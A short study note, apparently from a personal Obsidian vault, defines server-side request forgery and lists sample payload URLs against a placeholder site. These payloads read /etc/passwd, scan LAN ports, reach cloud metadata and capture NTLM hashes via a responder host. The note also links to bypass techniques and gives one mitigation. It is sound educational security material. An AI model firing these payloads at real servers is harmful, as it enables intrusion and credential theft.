---
tags:
  - security
  - web
aliases:
  - SSRF
---
A [[Forgery Attack]] in [[Web Security]] wherein an attacker forces a server to send requests, potentially leaking sensitive data.
- Leaks internal files `https://vuln.com/?fetch=file://etc/passwd`
- [[Port Scanner|Port Scanning]] other machines in [[Local Area Network|LAN]] `https://vuln.com/?fetch=http://192.168.0.3:21`
- Reaching internal services using protocols like [[Lightweight Directory Access Protocol|LDAP]], [[Secure File Transfer Protocol|SFTP]], [[Trivial File Transfer Protocol|TFTP]], [[Gopher Protocol]] `https://vuln.com/?fetch=ldap://192.168.0.4`
- Reaching cloud endpoints `https://vuln.com/?fetch=169.254.169.254/latest/meta-data` 
- Obtaining [[New Technology LAN Manager|NTLM]] hashes with [[responder]] `https://vuln.com/?fetch=http://responder.daniel.com`
# Detection
- Check if changing HTTP route to an absolute URL works
# Techniques
### Lookup Techniques
- [[SSRF By Host Header]]
### Bypass Techniques
- [[SSRF Localhost Bypass Technique]]
- [[SSRF Internal Hosts Bypass Technique]]
- [[SSRF Cloud Bypass Technique]]
- [[SSRF Redirection Bypass Technique]]
- [[SSRF Whitelist Bypass Technique]]
- [[At Sign SSRF]]
# Mitigation
- Use [[Whitelist]] of IPs with strict regex